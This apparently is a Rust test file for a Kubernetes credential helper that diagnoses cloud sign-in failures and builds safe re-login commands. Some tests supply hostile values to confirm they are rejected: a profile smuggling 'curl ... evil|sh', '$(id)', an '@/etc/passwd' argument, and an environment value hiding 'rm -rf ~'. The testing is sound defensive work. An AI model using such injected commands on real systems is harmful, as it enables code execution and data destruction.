    for (name, output, kind) in CLOUD_OUTPUT {
        let arguments: Vec<String> = match name {
            "ack-ram-tool" => ["credential-plugin", "get-credential", "--cluster-id", "c1"]
                .map(String::from)
                .into(),
            _ => ["exec-cred", "token", "--cluster-id", "cls-1"]
                .map(String::from)
                .into(),
        };
        let failure =
            ProviderFailure::diagnose(&Path::new("/usr/local/bin").join(name), &arguments, output);
        assert_eq!(failure.map(|f| f.kind), Some(kind), "{name} {output}");
    }
    let alibaba = ProviderFailure::new(Provider::Alibaba, FailureKind::SsoExpired);
    assert_eq!(
        alibaba.message(Some("profile ops")),
        "Alibaba Cloud profile ops: CloudSSO sign-in expired."
    );
    assert_eq!(
        ProviderFailure::for_failure(&err(
            ErrorKind::Authentication,
            "Cannot list /api/v1/pods. Alibaba Cloud profile ops: CloudSSO sign-in expired."
        )),
        Some(alibaba)
    );
    let of = |name: &str, args: &[&str]| {
        Provider::of(
            &Path::new("/usr/local/bin").join(name),
            &args.iter().map(|a| (*a).to_owned()).collect::<Vec<_>>(),
        )
    };
    assert_eq!(
        of("ack-ram-tool", &["credential-plugin", "get-token"]),
        Some(Provider::Alibaba)
    );
    assert_eq!(of("ack-ram-tool", &["rbac", "scan"]), None);
    assert_eq!(
        of("tke-cam-tool", &["exec-cred", "token"]),
        Some(Provider::Tencent)
    );
}

#[cfg(unix)]
#[tokio::test]
async fn alibaba_and_tencent_offer_their_cli_sign_ins() {
    let fixture = Fixture::new();
    let bin = fixture.0.join("bin");
    let alibaba = provider_request(
        &fixture,
        "ack-ram-tool",
        Some("aliyun"),
        &[
            "credential-plugin",
            "get-credential",
            "--cluster-id",
            "c1",
            "--api-version",
            "v1beta1",
            "--profile-name",
            "ops",
        ],
        json!([]),
    )
    .await;
    let command = |request: &ExecTrustRequest, provider, kind| {
        ProviderFailure::new(provider, kind)
            .command(request)
            .unwrap()
    };
    let cloudsso = command(&alibaba, Provider::Alibaba, FailureKind::SsoExpired).unwrap();
    assert_eq!(cloudsso.executable, bin.join("aliyun"));
    assert_eq!(
        cloudsso.arguments,
        ["configure", "--mode", "CloudSSO", "--profile", "ops"]
    );
    assert!(cloudsso.reads_input, "aliyun configure asks for values");
    assert_eq!(
        command(&alibaba, Provider::Alibaba, FailureKind::SignInExpired)
            .unwrap()
            .arguments,
        ["configure", "sso", "login", "--profile", "ops"]
    );
    assert_eq!(
        command(&alibaba, Provider::Alibaba, FailureKind::LoginExpired)
            .unwrap()
            .arguments,
        ["configure", "--mode", "OAuth", "--profile", "ops"]
    );
    assert!(command(&alibaba, Provider::Alibaba, FailureKind::CredentialsInvalid).is_none());
    let tencent = provider_request(
        &fixture,
        "tke-cam-tool",
        Some("tccli"),
        &[
            "exec-cred",
            "token",
            "--cluster-id",
            "cls-1",
            "--profile",
            "dev",
        ],
        json!([]),
    )
    .await;
    let login = command(&tencent, Provider::Tencent, FailureKind::SignInExpired).unwrap();
    assert_eq!(login.executable, bin.join("tccli"));
    assert_eq!(login.arguments, ["auth", "login", "--profile", "dev"]);
    assert!(!login.reads_input);
    let sso = provider_request(
        &fixture,
        "tke-cam-tool",
        Some("tccli"),
        &[
            "exec-cred",
            "token",
            "--cluster-id",
            "cls-1",
            "--profile",
            "dev",
            "--token-profile",
            "corp",
        ],
        json!([]),
    )
    .await;
    assert_eq!(
        command(&sso, Provider::Tencent, FailureKind::SignInExpired)
            .unwrap()
            .arguments,
        ["sso", "login", "--profile", "corp"]
    );
}

#[cfg(unix)]
#[tokio::test]
async fn a_command_that_asks_for_values_reads_the_typed_lines() {
    let fixture = Fixture::new();
    let request = provider_request(
        &fixture,
        "ack-ram-tool",
        None,
        &["credential-plugin", "get-credential", "--cluster-id", "c1"],
        json!([]),
    )
    .await;
    // aliyun beside the plugin asks for a region and echoes the answer.
    let aliyun = fixture.file(
        "bin/aliyun",
        "#!/bin/sh\nprintf 'Default Region Id [cn-hangzhou]: '\nread region\necho \"region=${region:-cn-hangzhou}\"\n",
    );
    {
        use std::os::unix::fs::PermissionsExt;
        std::fs::set_permissions(&aliyun, std::fs::Permissions::from_mode(0o700)).unwrap();
    }
    let command = ProviderFailure::new(Provider::Alibaba, FailureKind::SsoExpired)
        .command(&request)
        .unwrap()
        .unwrap();
    let (sender, mut output) = mpsc::channel(16);
    let (typed, input) = mpsc::channel(4);
    let run = tokio::spawn(async move { command.run(sender, Some(input)).await });
    let mut text = Vec::new();
    while !String::from_utf8_lossy(&text).contains("Default Region Id") {
        text.extend(
            tokio::time::timeout(Duration::from_secs(10), output.recv())
                .await
                .unwrap()
                .unwrap(),
        );
    }
    typed.send(b"\n".to_vec()).await.unwrap();
    run.await.unwrap().unwrap();
    while let Ok(chunk) = output.try_recv() {
        text.extend(chunk);
    }
    assert!(String::from_utf8_lossy(&text).contains("region=cn-hangzhou"));
}

#[test]
fn a_cloud_cli_larger_than_64_mib_is_hashed_as_it_streams() {
    let fixture = Fixture::new();
    // aliyun 3.5.1 is 86 MB; a sparse 90 MiB file stands in.
    let path = fixture.0.join("aliyun");
    std::fs::File::create(&path)
        .unwrap()
        .set_len(90 * 1024 * 1024)
        .unwrap();
    let streamed = executable_digest(&path).unwrap();
    let whole: [u8; 32] = Sha256::digest(std::fs::read(&path).unwrap()).into();
    assert_eq!(streamed, whole);
}

#[cfg(unix)]
#[tokio::test]
async fn another_providers_cli_gets_only_its_own_settings() {
    let fixture = Fixture::new();
    let azure = provider_request(
        &fixture,
        "kubelogin",
        Some("az"),
        &["get-token", "--login", "azurecli", "--server-id", "s"],
        json!([
            {"name": "BASH_ENV", "value": "/tmp/x.sh"},
            {"name": "PYTHONPATH", "value": "/tmp/evil"},
            {"name": "AZURE_CONFIG_DIR", "value": "/owned/azure"},
            {"name": "https_proxy", "value": "http://proxy.example:3128"},
        ]),
    )
    .await;
    let az = ProviderFailure::new(Provider::Azure, FailureKind::NotSignedIn)
        .command(&azure)
        .unwrap()
        .unwrap();
    assert_eq!(az.environment_names(), ["AZURE_CONFIG_DIR", "https_proxy"]);
    // The plugin's own CLI keeps the environment reviewed for it.
    let aws = provider_request(
        &fixture,
        "aws",
        None,
        &["eks", "get-token"],
        json!([{"name": "AWS_PROFILE", "value": "dev"}, {"name": "BASH_ENV", "value": "/tmp/x.sh"}]),
    )
    .await;
    let sso = ProviderFailure::new(Provider::Aws, FailureKind::SsoExpired)
        .command(&aws)
        .unwrap()
        .unwrap();
    assert_eq!(sso.environment_names(), ["AWS_PROFILE", "BASH_ENV"]);
}

#[cfg(unix)]
#[tokio::test]
async fn a_value_a_shell_reads_differently_is_never_passed_on() {
    let fixture = Fixture::new();
    for profile in [
        "x;curl${IFS}-s${IFS}evil|sh",
        "a$(id)",
        "dev\u{202e}",
        "team a",
    ] {
        let request = provider_request(
            &fixture,
            "aws",
            None,
            &["eks", "get-token", "--profile", profile],
            json!([]),
        )
        .await;
        // No sign-in to another (the default) profile instead.
        assert!(
            ProviderFailure::new(Provider::Aws, FailureKind::SsoExpired)
                .command(&request)
                .unwrap()
                .is_none(),
            "{profile}"
        );
    }
    let azure = provider_request(
        &fixture,
        "kubelogin",
        Some("az"),
        &[
            "get-token",
            "--login",
            "azurecli",
            "--server-id",
            "s",
            "--tenant-id",
            "@/etc/passwd",
        ],
        json!([]),
    )
    .await;
    let az = ProviderFailure::new(Provider::Azure, FailureKind::NotSignedIn)
        .command(&azure)
        .unwrap()
        .unwrap();
    // `az` would read `@file` values from disk.
    assert_eq!(az.arguments, ["login"]);
}

#[test]
fn a_terminal_gets_the_plugins_account_and_selectors_but_no_secret() {
    let args = |a: &[&str]| a.iter().map(|s| (*s).to_owned()).collect::<Vec<_>>();
    let env = |pairs: &[(&str, &str)]| {
        pairs
            .iter()
            .map(|(n, v)| ((*n).to_owned(), (*v).to_owned()))
            .collect::<Vec<_>>()
    };
    let names = |vars: Vec<(String, String)>| {
        vars.into_iter()
            .map(|(n, v)| format!("{n}={v}"))
            .collect::<Vec<_>>()
    };
    assert_eq!(
        names(Provider::Aws.terminal_environment(
            &args(&[
                "--region",
                "eu-west-1",
                "eks",
                "get-token",
                "--profile",
                "dev"
            ]),
            &env(&[
                ("AWS_CONFIG_FILE", "/owned/aws config"),
                ("AWS_SECRET_ACCESS_KEY", "never"),
                ("AWS_SESSION_TOKEN", "never"),
            ]),
        )),
        [
            "AWS_PROFILE=dev",
            "AWS_CONFIG_FILE=/owned/aws config",
            "AWS_REGION=eu-west-1"
        ]
    );
    assert_eq!(
        names(Provider::DigitalOcean.terminal_environment(
            &args(&[
                "kubernetes",
                "cluster",
                "kubeconfig",
                "exec-credential",
                "--context",
                "ops"
            ]),
            &env(&[("DIGITALOCEAN_ACCESS_TOKEN", "never")]),
        )),
        ["DIGITALOCEAN_CONTEXT=ops"]
    );
    assert_eq!(
        names(Provider::Alibaba.terminal_environment(
            &args(&["credential-plugin", "get-token", "--profile-name", "ops"]),
            &env(&[
                ("ALIBABA_CLOUD_ACCESS_KEY_SECRET", "never"),
                ("ALIBABA_CLOUD_REGION_ID", "cn-hangzhou")
            ]),
        )),
        [
            "ALIBABA_CLOUD_PROFILE=ops",
            "ALIBABA_CLOUD_REGION_ID=cn-hangzhou"
        ]
    );
    assert_eq!(
        names(
            Provider::Google
                .terminal_environment(&[], &env(&[("CLOUDSDK_CONFIG", "/owned/gcloud")]))
        ),
        ["CLOUDSDK_CONFIG=/owned/gcloud"]
    );
    // A control character never reaches a shell.
    assert!(
        Provider::Azure
            .terminal_environment(&[], &env(&[("AZURE_CONFIG_DIR", "/a\nrm -rf ~")]))
            .is_empty()
    );
}
